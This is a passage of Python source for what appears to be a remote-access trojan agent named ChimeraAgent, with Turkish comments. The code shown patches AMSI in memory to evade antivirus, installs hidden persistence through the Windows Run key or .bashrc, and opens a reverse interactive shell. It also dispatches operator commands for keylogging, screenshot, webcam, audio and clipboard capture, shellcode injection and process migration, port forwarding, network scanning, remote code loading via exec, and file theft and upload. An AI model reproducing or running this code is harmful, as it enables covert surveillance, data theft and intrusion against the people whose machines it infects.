            # Gerekli DLL'i yükle (Zaten yüklü olabilir ama garanti olsun)
            # LoadLibraryA yerine LoadLibraryW unicode için daha güvenli
            h_amsi = kernel32.LoadLibraryW("amsi.dll")
            if not h_amsi:
                return "[!] amsi.dll yüklenemedi (Sistemde AMSI olmayabilir)."

            # AmsiScanBuffer adresini bul
            get_proc_address = kernel32.GetProcAddress
            get_proc_address.argtypes = [wintypes.HMODULE, ctypes.c_char_p]
            get_proc_address.restype = ctypes.c_void_p

            # Obfuscation: Fonksiyon adını parça parça birleştir (String taramasından kaçmak için)
            func_name = b"Amsi" + b"Scan" + b"Buffer"
            amsi_scan_buffer_addr = get_proc_address(h_amsi, func_name)

            if not amsi_scan_buffer_addr:
                return "[!] AmsiScanBuffer adresi bulunamadı."

            # Mimariye uygun patch hazırla
            if struct.calcsize("P") * 8 == 64:
                # x64 Patch
                # mov eax, 0x80070057 (E_INVALIDARG)
                # ret
                patch = b"\\xB8\\x57\\x00\\x07\\x80\\xC3"
            else:
                # x86 Patch
                # mov eax, 0x80070057
                # ret 0x18 (Argümanları temizle - Stdcall)
                patch = b"\\xB8\\x57\\x00\\x07\\x80\\xC2\\x18\\x00"

            # Bellek korumasını değiştir (RWX yap)
            # PAGE_EXECUTE_READWRITE = 0x40
            old_protect = ctypes.c_ulong()

            # VirtualProtect(lpAddress, dwSize, flNewProtect, lpflOldProtect)
            if not kernel32.VirtualProtect(
                ctypes.c_void_p(amsi_scan_buffer_addr),
                len(patch),
                0x40,
                ctypes.byref(old_protect),
            ):
                return f"[!] Bellek izni değiştirilemedi. Hata Kodu: {kernel32.GetLastError()}"

            # Patch'i uygula (memmove veya pointer ile yazma)
            # ctypes.memmove daha güvenilir
            ctypes.memmove(ctypes.c_void_p(amsi_scan_buffer_addr), patch, len(patch))

            # Bellek korumasını eski haline getir
            kernel32.VirtualProtect(
                ctypes.c_void_p(amsi_scan_buffer_addr),
                len(patch),
                old_protect,
                ctypes.byref(old_protect),
            )

            return f"[+] AMSI Bypass başarıyla uygulandı! (Adres: {hex(amsi_scan_buffer_addr)})"

        except Exception as e:
            return f"[!] AMSI Bypass hatası: {e!s}"

    # --------------------------------------------------------
    # Persistence (Kalıcılık) Teknikleri
    # --------------------------------------------------------
    def install_persistence(self) -> str:
        """Ajanı sistem başlangıcında çalışacak şekilde ayarlar.

        Windows: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
        Linux: .bashrc veya crontab

        Returns:
            str: İşlem sonucu
        """
        try:
            # Mevcut dosya yolunu al
            current_exe = os.path.abspath(sys.argv[0])

            if sys.platform == "win32":
                try:
                    import winreg

                    key = winreg.HKEY_CURRENT_USER
                    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"

                    # Registry anahtarını aç
                    with winreg.OpenKey(key, key_path, 0, winreg.KEY_WRITE) as reg_key:
                        winreg.SetValueEx(
                            reg_key, "ChimeraUpdate", 0, winreg.REG_SZ, current_exe
                        )

                    return f"[+] Kalıcılık eklendi (Registry Run Key): {current_exe}"
                except Exception as e:
                    return f"[!] Registry hatası: {e!s}"

            else:
                # Linux/Unix Persistence
                try:
                    # Yöntem 1: .bashrc (Kullanıcı login olduğunda çalışır)
                    bashrc_path = os.path.expanduser("~/.bashrc")
                    if os.path.exists(bashrc_path):
                        # Zaten ekli mi kontrol et
                        with open(bashrc_path) as f:
                            if "ChimeraAgent" in f.read():
                                return "[!] Kalıcılık zaten .bashrc dosyasında mevcut."

                        # Arka planda çalışacak şekilde ekle
                        # (nohup ... &)
                        cmd = f"\n# ChimeraAgent Persistence\nnohup python3 {current_exe} >/dev/null 2>&1 &\n"

                        with open(bashrc_path, "a") as f:
                            f.write(cmd)

                        return f"[+] Kalıcılık eklendi (.bashrc): {current_exe}"
                    else:
                        # Yöntem 2: Crontab (Eğer .bashrc yoksa)
                        # Not: Crontab manipülasyonu biraz daha karmaşık olabilir, şimdilik .bashrc yeterli.
                        return "[!] .bashrc bulunamadı, kalıcılık eklenemedi."

                except Exception as e:
                    return f"[!] Linux Persistence hatası: {e!s}"

        except Exception as e:
            return f"[!] Kalıcılık hatası: {e!s}"

    def remove_persistence(self) -> str:
        """Kalıcılık ayarlarını temizler."""
        try:
            if sys.platform == "win32":
                try:
                    import winreg

                    key = winreg.HKEY_CURRENT_USER
                    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"

                    with winreg.OpenKey(key, key_path, 0, winreg.KEY_WRITE) as reg_key:
                        winreg.DeleteValue(reg_key, "ChimeraUpdate")

                    return "[+] Kalıcılık kaldırıldı (Registry temizlendi)."
                except FileNotFoundError:
                    return "[!] Kalıcılık zaten yok veya bulunamadı."
                except Exception as e:
                    return f"[!] Registry temizleme hatası: {e!s}"
            else:
                try:
                    bashrc_path = os.path.expanduser("~/.bashrc")
                    if os.path.exists(bashrc_path):
                        with open(bashrc_path) as f:
                            lines = f.readlines()

                        # ChimeraAgent içeren satırları filtrele
                        new_lines = []
                        removed = False
                        skip = False

                        for line in lines:
                            if "# ChimeraAgent Persistence" in line:
                                skip = True
                                removed = True
                                continue
                            if skip and "ChimeraAgent" in line:  # Payload satırı
                                continue
                            if skip and line.strip() == "":  # Sonraki boş satır
                                skip = False
                                continue
                            if not skip:
                                new_lines.append(line)

                        if removed:
                            with open(bashrc_path, "w") as f:
                                f.writelines(new_lines)
                            return "[+] Kalıcılık kaldırıldı (.bashrc temizlendi)."
                        else:
                            return "[!] .bashrc içinde kalıcılık izi bulunamadı."
                    else:
                        return "[!] .bashrc dosyası bulunamadı."
                except Exception as e:
                    return f"[!] Linux temizleme hatası: {e!s}"
        except Exception as e:
            return f"[!] Kalıcılık kaldırma hatası: {e!s}"

    # --------------------------------------------------------
    # Komut Çalıştırma
    # --------------------------------------------------------
    def shell_mode(self):
        """Etkileşimli shell modunu başlatır (Ayrı TCP Tüneli).

        C2 soketini korumak için shell I/O ayrı bir TCP bağlantısı üzerinden
        yapılır. Bu sayede shell kapatıldığında ana C2 bağlantısı kopmaz.

        Returns:
            str: Sentinel değer — ana döngü bunu cevap olarak göndermez.
        """
        # Shell komutunu belirle
        if sys.platform == "win32":
            shell_cmd = "cmd.exe"
        else:
            shell_cmd = "/bin/bash -i" if os.path.exists("/bin/bash") else "/bin/sh -i"

        # ── 1. Shell tüneli için ayrı TCP listener aç ──────────────
        try:
            tunnel_srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            tunnel_srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            tunnel_srv.bind(("0.0.0.0", 0))  # OS rastgele port atar
            tunnel_port = tunnel_srv.getsockname()[1]
            tunnel_srv.listen(1)
            tunnel_srv.settimeout(30)  # 30 sn içinde handler bağlanmalı
        except Exception as e:
            return f"[!] Shell tüneli açılamadı: {e}"

        # ── 2. Handler'a tünel portunu bildir (C2 üzerinden) ───────
        self.send_data(f"SHELL_TUNNEL:{tunnel_port}")

        # ── 3. Handler'ın tünel bağlantısını kabul et ──────────────
        try:
            shell_sock, _ = tunnel_srv.accept()
        except TimeoutError:
            tunnel_srv.close()
            return "[!] Shell tüneli zaman aşımı: Handler bağlanamadı."
        except Exception as e:
            tunnel_srv.close()
            return f"[!] Shell tüneli kabul hatası: {e}"
        finally:
            tunnel_srv.close()  # Listener artık gereksiz

        # ── 4. Subprocess başlat ───────────────────────────────────
        try:
            process = subprocess.Popen(
                shell_cmd,
                shell=True,
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                bufsize=0,  # Unbuffered I/O
            )
        except Exception as e:
            shell_sock.close()
            return f"[!] Shell başlatılamadı: {e}"

        # ── 5. Raw I/O — shell_sock ↔ subprocess ──────────────────
        stop_event = threading.Event()

        def sock_to_proc():
            """Shell Socket -> Process STDIN"""
            while not stop_event.is_set():
                try:
                    data = shell_sock.recv(4096)
                    if not data:
                        stop_event.set()
                        break

                    # Çıkış kontrolü
                    if b"exit_shell_mode_now" in data:
                        stop_event.set()
                        break

                    process.stdin.write(data)
                    process.stdin.flush()
                except Exception:
                    stop_event.set()
                    break

        def proc_to_sock():
            """Process STDOUT -> Shell Socket"""
            while not stop_event.is_set():
                try:
                    byte = process.stdout.read(1)
                    if not byte:
                        stop_event.set()
                        break
                    shell_sock.send(byte)
                except Exception:
                    stop_event.set()
                    break

        t1 = threading.Thread(target=sock_to_proc, daemon=True)
        t2 = threading.Thread(target=proc_to_sock, daemon=True)
        t1.start()
        t2.start()

        # Biri durana kadar bekle
        while not stop_event.is_set():
            time.sleep(0.1)
            if not t1.is_alive() or not t2.is_alive():
                stop_event.set()

        # ── 6. Temizlik — sadece shell soketini kapat ─────────────
        with contextlib.suppress(BaseException):
            process.terminate()
        with contextlib.suppress(BaseException):
            shell_sock.close()

        # C2 soketi (self.sock) DOKUNULMAZ — bağlantı kopmaz
        return "__SHELL_COMPLETED__"

    @staticmethod
    def _module_functions(module: types.ModuleType) -> list[str]:
        """Modülde tanımlı public fonksiyon adlarını sıralı döndürür."""
        module_name = getattr(module, "__name__", "")
        return sorted(
            name
            for name, obj in vars(module).items()
            if callable(obj)
            and not name.startswith("_")
            and getattr(obj, "__module__", None) == module_name
        )

    @staticmethod
    def _runmodule_usage(
        module_name: str, func_name: str, func: object, sig: object = None
    ) -> str:
        """Fonksiyon imzasından çalıştırma örneği üretir."""
        if sig is None:
            try:
                sig = inspect.signature(func)
            except (TypeError, ValueError):
                return f"runmodule {module_name} {func_name}"

        params: list[str] = []
        for param in sig.parameters.values():
            if param.kind in (
                inspect.Parameter.VAR_POSITIONAL,
                inspect.Parameter.VAR_KEYWORD,
            ):
                continue
            if param.default is inspect.Parameter.empty:
                params.append(f"<{param.name}>")
            else:
                params.append(f"[{param.name}]")

        tail = f" {' '.join(params)}" if params else ""
        return f"runmodule {module_name} {func_name}{tail}"

    def execute_command(self, cmd: str) -> str:
        """Sistem komutu çalıştırır.

        Args:
            cmd: Çalıştırılacak komut.

        Returns:
            str: Komut çıktısı.
        """
        cmd_lower = cmd.strip().lower()

        # Özel komutlar
        if cmd_lower == "terminate":
            self.running = False
            return "Agent sonlandırılıyor..."

        # Sistem bilgisi komutu
        if cmd_lower == "sysinfo":
            return self.get_detailed_sysinfo()

        # Ortam analizi komutu (AV/EDR ve VM tespiti)
        if cmd_lower == "detect":
            return self.detect_environment()

        # Ekran görüntüsü komutu (RAM üzerinden capture & transfer)
        if cmd_lower.startswith("screenshot"):
            try:
                parts = cmd_lower.strip().split()
                quality = 100
                fmt = "png"
                if len(parts) > 1:
                    quality = int(parts[1])
                if len(parts) > 2:
                    fmt = parts[2].lower()
                return self.take_screenshot(quality, fmt)
            except ValueError:
                return "[!] Geçersiz screenshot kalitesi (1-100)."

        # Webcam Görüntüsü
        if cmd_lower == "webcam_snap":
            return self.take_webcam_snap()

        # Audio Kaydı
        if cmd_lower.startswith("audio_record"):
            try:
                parts = cmd_lower.strip().split()
                seconds = 5
                if len(parts) > 1:
                    seconds = int(parts[1])
                return self.record_audio(seconds)
            except ValueError:
                return "[!] Geçersiz süre (saniye)."

        # Keylogger Komutları
        if cmd_lower == "keylogger_start":
            if sys.platform != "win32":
                return (
                    "[!] Keylogger şu an sadece Windows sistemlerde desteklenmektedir."
                )

            if self.keylogger.start():
                return "[+] Keylogger başlatıldı (Arka planda çalışıyor)."
            else:
                return "[!] Keylogger zaten çalışıyor veya başlatılamadı."

        if cmd_lower == "keylogger_stop":
            if self.keylogger.stop():
                return "[+] Keylogger durduruldu."
            else:
                return "[!] Keylogger çalışmıyor."

        if cmd_lower == "keylogger_dump":
            logs = self.keylogger.dump()
            if not logs:
                return "KEYLOGGER_EMPTY"

            # Logları Base64 encode et (Transfer güvenliği için)
            b64_logs = base64.b64encode(logs.encode("utf-8")).decode("utf-8")
            return f"KEYLOG_DUMP:{b64_logs}"

        # Clipboard Komutları
        if cmd_lower == "clipboard_get":
            content = self.clipboard.get_text()
            if not content:
                content = "[Pano Boş]"

            # İçeriği güvenli transfer için base64 ile kodla
            # (Özel karakterler veya newlinelar protokolü bozmasın diye)
            b64_content = base64.b64encode(content.encode("utf-8")).decode("utf-8")
            return f"CLIPBOARD_DATA:{b64_content}"

        if cmd_lower == "amsi_bypass":
            return self.bypass_amsi()

        # Persistence (Kalıcılık) Komutları
        if cmd_lower == "persistence_install":
            return self.install_persistence()

        if cmd_lower == "persistence_remove":
            return self.remove_persistence()

        # ── Process Injection / Migration ──────────────────────

        # inject_list: Enjeksiyona uygun process'leri göster
        if cmd_lower == "inject_list":
            return self.injector.list_injectable_processes()

        # inject_shellcode <PID> <HEX_SHELLCODE>
        #   Shellcode'u hex string olarak alır ve hedef PID'e enjekte eder.
        #   Örnek: inject_shellcode 1234 fc4883e4f0...
        if cmd_lower.startswith("inject_shellcode "):
            try:
                parts = cmd.strip().split(None, 2)
                if len(parts) < 3:
                    return "[!] Kullanım: inject_shellcode <PID> <HEX_SHELLCODE>"

                target_pid = int(parts[1])
                hex_sc = parts[2].strip()

                # Hex string'i bytes'a çevir (boşluk/\x prefix toleranslı)
                hex_sc_clean = (
                    hex_sc.replace(" ", "").replace("\\x", "").replace("0x", "")
                )
                shellcode = bytes.fromhex(hex_sc_clean)

                # NtCreateThreadEx kullanılsın mı? (prefix: nt:)
                use_nt = False
                if parts[2].strip().startswith("nt:"):
                    use_nt = True
                    hex_sc_clean = (
                        parts[2][3:]
                        .strip()
                        .replace(" ", "")
                        .replace("\\x", "")
                        .replace("0x", "")
                    )
                    shellcode = bytes.fromhex(hex_sc_clean)

                return self.injector.inject_shellcode(
                    target_pid, shellcode, use_nt=use_nt
                )

            except ValueError as e:
                return f"[!] Geçersiz PID veya shellcode formatı: {e!s}"
            except Exception as e:
                return f"[!] inject_shellcode hatası: {e!s}"

        # inject_shellcode_b64 <PID> <B64_SHELLCODE>
        #   Base64 encoded shellcode ile enjeksiyon (handler tarafından kullanılır).
        if cmd_lower.startswith("inject_shellcode_b64 "):
            try:
                parts = cmd.strip().split(None, 2)
                if len(parts) < 3:
                    return "[!] Kullanım: inject_shellcode_b64 <PID> <BASE64_SHELLCODE>"

                target_pid = int(parts[1])
                use_nt = False
                b64_raw = parts[2].strip()

                if b64_raw.startswith("nt:"):
                    use_nt = True
                    b64_raw = b64_raw[3:]

                shellcode = base64.b64decode(b64_raw)
                return self.injector.inject_shellcode(
                    target_pid, shellcode, use_nt=use_nt
                )

            except Exception as e:
                return f"[!] inject_shellcode_b64 hatası: {e!s}"

        # inject_migrate <PID>  &  inject_migrate <PID> <B64_SHELLCODE>
        #   Migration: varsa shellcode ile, yoksa bilgi verir.
        if cmd_lower.startswith("inject_migrate"):
            try:
                parts = cmd.strip().split(None, 2)
                if len(parts) < 2:
                    return "[!] Kullanım: inject_migrate <PID> [B64_SHELLCODE]"

                target_pid = int(parts[1])

                if len(parts) == 3:
                    # B64 shellcode verildi → geçici dosyaya yaz, migrate et, sil
                    shellcode = base64.b64decode(parts[2].strip())
                    tmp_sc_path = os.path.join(
                        __import__("tempfile").gettempdir(),
                        f".mig_{os.getpid()}_{target_pid}.bin",
                    )
                    try:
                        with open(tmp_sc_path, "wb") as _f:
                            _f.write(shellcode)
                        result = self.injector.migrate(target_pid, tmp_sc_path)
                    finally:
                        with contextlib.suppress(Exception):
                            os.remove(tmp_sc_path)
                    return result
                else:
                    return self.injector.migrate(target_pid)

            except ValueError as e:
                return f"[!] Geçersiz PID: {e!s}"
            except Exception as e:
                return f"[!] inject_migrate hatası: {e!s}"

        if cmd_lower.startswith("clipboard_set "):
            try:
                # Komuttan metni ayır (clipboard_set <text>)
                text_to_set = cmd[14:].strip()  # "clipboard_set " uzunluğu 14

                # Eğer base64 olarak gönderilmişse decode et (opsiyonel, şimdilik raw text)
                # Ancak kullanıcı direkt "clipboard_set hello world" yazarsa raw metindir.

                if self.clipboard.set_text(text_to_set):
                    return f"[+] Pano içeriği değiştirildi: '{text_to_set[:20]}...'"
                else:
                    return "[!] Pano içeriği değiştirilemedi."
            except Exception as e:
                return f"[!] Pano yazma hatası: {e!s}"

        # ── Port Forwarding ────────────────────────────
        if cmd_lower.startswith("portfwd "):
            try:
                pf_parts = cmd.strip().split()
                sub_cmd = pf_parts[1].lower() if len(pf_parts) > 1 else ""

                if sub_cmd == "add":
                    # portfwd add -L <bind> -r <remote> -p <port>
                    bind_port = 0
                    remote_host = ""
                    remote_port = 0
                    bind_host = "127.0.0.1"

                    for i, part in enumerate(pf_parts):
                        if part.lower() == "-l" and i + 1 < len(pf_parts):
                            bind_port = int(pf_parts[i + 1])
                        elif part.lower() == "-r" and i + 1 < len(pf_parts):
                            remote_host = pf_parts[i + 1]
                        elif part.lower() == "-p" and i + 1 < len(pf_parts):
                            remote_port = int(pf_parts[i + 1])

                    if not bind_port or not remote_host or not remote_port:
                        return "[!] Kullanım: portfwd add -L <bind_port> -r <remote_host> -p <remote_port>"

                    return self.port_forwarder.add(
                        bind_host, bind_port, remote_host, remote_port
                    )

                elif sub_cmd == "del":
                    if len(pf_parts) < 3:
                        return "[!] Kullanım: portfwd del <id>"
                    tunnel_id = int(pf_parts[2])
                    return self.port_forwarder.remove(tunnel_id)

                elif sub_cmd == "list":
                    return self.port_forwarder.list_tunnels()

                elif sub_cmd == "stop":
                    return self.port_forwarder.stop_all()

                else:
                    return (
                        "[!] Geçersiz alt komut. Kullanım:\n"
                        "    portfwd add -L <bind_port> -r <remote_host> -p <remote_port>\n"
                        "    portfwd list\n"
                        "    portfwd del <id>\n"
                        "    portfwd stop"
                    )
            except ValueError as e:
                return f"[!] Geçersiz parametre formatı: {e}"
            except Exception as e:
                return f"[!] Port forwarding hatası: {e}"

        # ── Network Scanner ─────────────────────────────
        if cmd_lower.startswith("netscan "):
            try:
                ns_parts = cmd.strip().split()
                sub_cmd = ns_parts[1].lower() if len(ns_parts) > 1 else ""

                if sub_cmd == "sweep":
                    # netscan sweep <CIDR> [timeout]
                    if len(ns_parts) < 3:
                        return "[!] Kullanım: netscan sweep <CIDR> [timeout]\n    Örnek: netscan sweep 192.168.1.0/24"
                    cidr = ns_parts[2]
                    timeout = int(ns_parts[3]) if len(ns_parts) > 3 else 1
                    return self.net_scanner.ping_sweep(cidr, timeout=timeout)

                elif sub_cmd == "arp":
                    # netscan arp [CIDR]
                    cidr = ns_parts[2] if len(ns_parts) > 2 else "0.0.0.0/0"
                    return self.net_scanner.arp_scan(cidr)

                elif sub_cmd == "ports":
                    # netscan ports <HOST> [port_aralığı] [timeout]
                    # Örnekler:
                    #   netscan ports 192.168.1.1
                    #   netscan ports 192.168.1.1 1-1024
                    #   netscan ports 192.168.1.1 22,80,443,3389
                    #   netscan ports 192.168.1.1 1-65535 0.3
                    if len(ns_parts) < 3:
                        return (
                            "[!] Kullanım: netscan ports <HOST> [port_aralığı] [timeout]\n"
                            "    Örnek: netscan ports 192.168.1.1\n"
                            "    Örnek: netscan ports 192.168.1.1 1-1024\n"
                            "    Örnek: netscan ports 192.168.1.1 22,80,443,3389"
                        )
                    host = ns_parts[2]
                    port_range = ns_parts[3] if len(ns_parts) > 3 else "1-1024"
                    timeout = float(ns_parts[4]) if len(ns_parts) > 4 else 0.5
                    return self.net_scanner.port_scan(
                        host, port_range=port_range, timeout=timeout
                    )

                else:
                    return (
                        "[!] Geçersiz alt komut. Kullanım:\n"
                        "    netscan sweep <CIDR> [timeout]       - Ping sweep (host keşfi)\n"
                        "    netscan arp [CIDR]                   - ARP tablosu taraması\n"
                        "    netscan ports <HOST> [aralık] [timeout] - TCP port taraması"
                    )
            except ValueError as e:
                return f"[!] Geçersiz parametre: {e}"
            except Exception as e:
                return f"[!] Network scan hatası: {e}"

        # Özel komutlar - Shell
        if cmd_lower == "shell":
            # shell_mode artık ayrı tünel kullanıyor, C2 soketine dokunmuyor.
            # Tünel port bilgisini kendi gönderir, sentinel döner.
            return self.shell_mode()

        # Modül Yönetimi - Hafızadan modül yükleme ve çalıştırma
        if cmd_lower.startswith("loadmodule "):
            try:
                # Format: loadmodule <name> <b64_code>
                parts = cmd.split(" ", 2)
                if len(parts) < 3:
                    return (
                        "[!] Bu komut ajan tarafında base64 içerik bekler.\n"
                        "    Sizin kullanmanız gereken: loadmodule <ad_veya_yol>\n"
                        "    Örnek: loadmodule enum_system  →  runmodule enum_system run"
                    )

                module_name = parts[1]
                b64_code = parts[2]

                # Base64 decode
                code = base64.b64decode(b64_code).decode("utf-8")

                # Yeni modül oluştur
                mod = types.ModuleType(module_name)

                # Kodu modül context'inde çalıştır
                exec(code, mod.__dict__)

                # Modülü sisteme kaydet
                sys.modules[module_name] = mod
                self.loaded_modules[module_name] = mod

                funcs = self._module_functions(mod)
                if not funcs:
                    return (
                        f"[+] Modül '{module_name}' başarıyla yüklendi.\n"
                        "    Public fonksiyon yok; üst seviye kod çalıştı."
                    )

                default_func = "run" if "run" in funcs else funcs[0]
                usage = self._runmodule_usage(
                    module_name, default_func, getattr(mod, default_func)
                )
                return (
                    f"[+] Modül '{module_name}' başarıyla yüklendi.\n"
                    f"    Fonksiyonlar: {', '.join(funcs)}\n"
                    f"    Çalıştır: {usage}"
                )
            except Exception as e:
                return f"[!] Modül yükleme hatası: {e!s}"

        elif cmd_lower == "runmodule" or cmd_lower.startswith("runmodule "):
            try:
                # Format: runmodule <name> [func] [args...]
                parts = cmd.strip().split()
                if len(parts) < 2:
                    return (
                        "[!] Kullanım: runmodule <modül_adı> [fonksiyon]\n"
                        "    Örnek   : runmodule example_post run\n"
                        "    Yüklü modüller: listmodules | Yerel modüller: modules"
                    )

                # Argüman olarak gelen modül adı da virgülle yazılabilir: 'runmodule foo,'.
                module_name = parts[1].rstrip(" ,")
                func_name = parts[2].strip(" ,") if len(parts) > 2 else "run"
                args = [arg.rstrip(",") for arg in parts[3:]]

                if module_name not in self.loaded_modules:
                    known = ", ".join(sorted(self.loaded_modules)) or "yok"
                    return (
                        f"[!] Hata: '{module_name}' modülü yüklü değil.\n"
                        f"    Yüklü modüller: {known}  (liste: listmodules)\n"
                        "    Kullanım: loadmodule <ad_veya_yol>  →  runmodule <ad> [fonksiyon]\n"
                        f"    Örnek   : loadmodule {module_name}  →  "
                        f"runmodule {module_name} run"
                    )

                mod = self.loaded_modules[module_name]
                funcs = self._module_functions(mod)

                if not callable(getattr(mod, func_name, None)):
                    available = ", ".join(funcs) or "yok"
                    default_func = "run" if "run" in funcs else (funcs[0] if funcs else "run")
                    return (
                        f"[!] Hata: '{func_name}' fonksiyonu bulunamadı.\n"
                        f"    Mevcut fonksiyonlar: {available}\n"
                        "    Kullanım: runmodule <modül> [fonksiyon]  (varsayılan: run)\n"
                        f"    Örnek   : runmodule {module_name} {default_func}"
                    )

                # Fonksiyonu çalıştır
                func = getattr(mod, func_name)

                # Argümanları çağırmadan önce imzaya göre doğrula; yanlış
                # kullanımda hedefte traceback yerine örnek komut dön.
                try:
                    sig = inspect.signature(func)
                except (TypeError, ValueError):
                    sig = None
                if sig is not None:
                    try:
                        sig.bind(*args)
                    except TypeError as exc:
                        return (
                            f"[!] Hata: '{func_name}' argümanları uyuşmuyor: {exc}\n"
                            "    Doğru kullanım: "
                            f"{self._runmodule_usage(module_name, func_name, func, sig)}\n"
                            "    Fonksiyonlar: listmodules"
                        )

                # Argümanları dinamik olarak ilet
                if args:
                    result = func(*args)
                else:
                    result = func()

                return (
                    str(result)
                    if result is not None
                    else "[+] Fonksiyon çalıştırıldı (Dönüş değeri yok)."
                )
            except Exception as e:
                return f"[!] Modül çalıştırma hatası: {e!s}"

        elif cmd.strip() == "listmodules":
            if not self.loaded_modules:
                return "[-] Yüklü modül yok. Yüklemek için: loadmodule <dosya>"
            lines = ["Yüklü Modüller:"]
            for name, mod in self.loaded_modules.items():
                funcs = self._module_functions(mod)
                funcs_text = ", ".join(funcs) if funcs else "(fonksiyon yok)"
                lines.append(f"- {name}: {funcs_text}")
            lines.append("Çalıştır: runmodule <ad> [fonksiyon]")
            return "\n".join(lines)

        # Özel komutlar - Dizin Değiştirme (cd)
        if cmd_lower.startswith("cd "):
            try:
                target_dir = cmd.strip()[3:].strip()
                if not target_dir:
                    return f"[+] Mevcut dizin: {os.getcwd()}"
                os.chdir(target_dir)
                return f"[+] Dizin değiştirildi: {os.getcwd()}"
            except FileNotFoundError:
                return f"[!] Hata: Dizin bulunamadı: {target_dir}"
            except Exception as e:
                return f"[!] Hata: {e!s}"

        # Özel komutlar - Mevcut Dizin (pwd)
        elif cmd_lower == "pwd":
            return os.getcwd()

        # Özel komutlar - Dizin Listeleme (ls)
        # Kullanım: ls veya ls <path>
        elif cmd_lower.startswith("ls"):
            try:
                target_dir = cmd.strip()[3:].strip()
                if not target_dir:
                    target_dir = os.getcwd()

                if not os.path.exists(target_dir):
                    return f"[!] Hata: Dizin bulunamadı: {target_dir}"

                entries = os.listdir(target_dir)
                output = f"Dizin Listesi: {target_dir}\n"
                output += "-" * 50 + "\n"

                # Dosya ve klasörleri ayrıştır
                dirs = []
                files = []
                for entry in entries:
                    full_path = os.path.join(target_dir, entry)
                    if os.path.isdir(full_path):
                        dirs.append(f"[DIR]  {entry}")
                    else:
                        size = os.path.getsize(full_path)
                        files.append(f"[FILE] {entry} ({size} bytes)")

                output += "\n".join(sorted(dirs) + sorted(files))
                return output
            except Exception as e:
                return f"[!] Listeleme hatası: {e!s}"

        # Özel komutlar - Klasör Oluşturma (mkdir)
        elif cmd_lower.startswith("mkdir "):
            try:
                path = cmd.strip()[6:].strip()
                os.makedirs(path, exist_ok=True)
                return f"[+] Klasör oluşturuldu: {path}"
            except Exception as e:
                return f"[!] Oluşturma hatası: {e!s}"

        # Özel komutlar - Dosya/Klasör Silme (rm)
        elif cmd_lower.startswith("rm "):
            try:
                path = cmd.strip()[3:].strip()
                if os.path.isdir(path):
                    import shutil

                    shutil.rmtree(path)
                    return f"[+] Klasör silindi: {path}"
                elif os.path.isfile(path):
                    os.remove(path)
                    return f"[+] Dosya silindi: {path}"
                else:
                    return f"[!] Bulunamadı: {path}"
            except Exception as e:
                return f"[!] Silme hatası: {e!s}"

        # Özel komutlar - Dosya İndirme (download)
        # Kullanım: download <remote_path>
        elif cmd_lower.startswith("download "):
            try:
                file_path = cmd.strip()[9:].strip()
                if not os.path.exists(file_path):
                    return f"[!] Hata: Dosya bulunamadı: {file_path}"

                if os.path.isdir(file_path):
                    return "[!] Hata: Bu bir klasör, dosya değil."

                with open(file_path, "rb") as f:
                    file_content = f.read()
                    b64_content = base64.b64encode(file_content).decode("utf-8")

                # Özel bir prefix ile gönderiyoruz ki handler bunu anlayıp dosyaya yazabilsin
                return f"DOWNLOAD_OK:{b64_content}"
            except Exception as e:
                return f"[!] İndirme hatası: {e!s}"

        # Chunked Download
        elif cmd_lower.startswith("download_chunk "):
            try:
                parts = cmd.split(" ", 3)
                if len(parts) < 4:
                    return "[!] Hata: download_chunk <remote_path> <offset> <size>"

                file_path = parts[1].strip()
                offset = int(parts[2].strip())
                size = int(parts[3].strip())

                if not os.path.exists(file_path):
                    return f"[!] Hata: Dosya bulunamadı: {file_path}"

                if os.path.isdir(file_path):
                    return "[!] Hata: Bu bir klasör, dosya değil."

                with open(file_path, "rb") as f:
                    f.seek(offset)
                    chunk_data = f.read(size)
                    b64_content = base64.b64encode(chunk_data).decode("utf-8")

                return f"DOWNLOAD_CHUNK_OK:{b64_content}"
            except Exception as e:
                return f"[!] İndirme hatası: {e!s}"

        # Dosya boyutu (Chunked Transfer İçin)
        elif cmd_lower.startswith("file_size "):
            try:
                file_path = cmd.strip()[10:].strip()
                if not os.path.exists(file_path):
                    return f"FILE_SIZE_ERROR:Bulunamadı:{file_path}"
                if os.path.isdir(file_path):
                    return f"FILE_SIZE_ERROR:Klasör_okunamaz:{file_path}"
                size = os.path.getsize(file_path)
                return f"FILE_SIZE_OK:{size}"
            except Exception as e:
                return f"FILE_SIZE_ERROR:{e!s}"

        # Özel komutlar - Dosya Yükleme (upload)
        # Kullanım: upload <hedef_yol> <b64_data>
        # (Bu komut handler tarafından oluşturulur)
        elif cmd.startswith("upload "):
            try:
                # İlk boşluğa kadar komut, ikinci boşluğa kadar path, kalanı data
                parts = cmd.split(" ", 2)
                if len(parts) < 3:
                    return "[!] Hata: upload <path> <b64_data>"

                target_path = parts[1]
                b64_data = parts[2]

                file_content = base64.b64decode(b64_data)

                with open(target_path, "wb") as f:
                    f.write(file_content)

                return f"[+] Dosya başarıyla yüklendi: {target_path} ({len(file_content)} bytes)"
            except Exception as e:
                return f"[!] Yükleme hatası: {e!s}"

        # Chunked Upload
        elif cmd.startswith("upload_chunk "):
            try:
                parts = cmd.split(" ", 3)
                if len(parts) < 4:
                    return "[!] Hata: upload_chunk <path> <offset> <b64_data>"

                target_path = parts[1]
                offset = int(parts[2])
                b64_data = parts[3]

                file_content = base64.b64decode(b64_data)

                mode = "r+b" if os.path.exists(target_path) else "wb"
                if offset == 0:
                    mode = "wb"

                with open(target_path, mode) as f:
                    f.seek(offset)
                    f.write(file_content)

                return f"[+] Chunk başarıyla yüklendi: {target_path} offset {offset} ({len(file_content)} bytes)"
            except Exception as e:
                return f"[!] Yükleme hatası: {e!s}"

        try:
            # Komutu gizli pencerede çalıştır
            startupinfo = None
            if sys.platform == "win32":
                startupinfo = subprocess.STARTUPINFO()
                startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
                startupinfo.wShowWindow = 0  # SW_HIDE

            # stderr=subprocess.STDOUT ile hataları da çıktıya ekle
            proc = subprocess.Popen(
                cmd,
                shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                stdin=subprocess.PIPE,
                startupinfo=startupinfo,
            )
            stdout, _ = proc.communicate(timeout=30)

            # Windows için decoding (cp1254, utf-8 vs.)
            try:
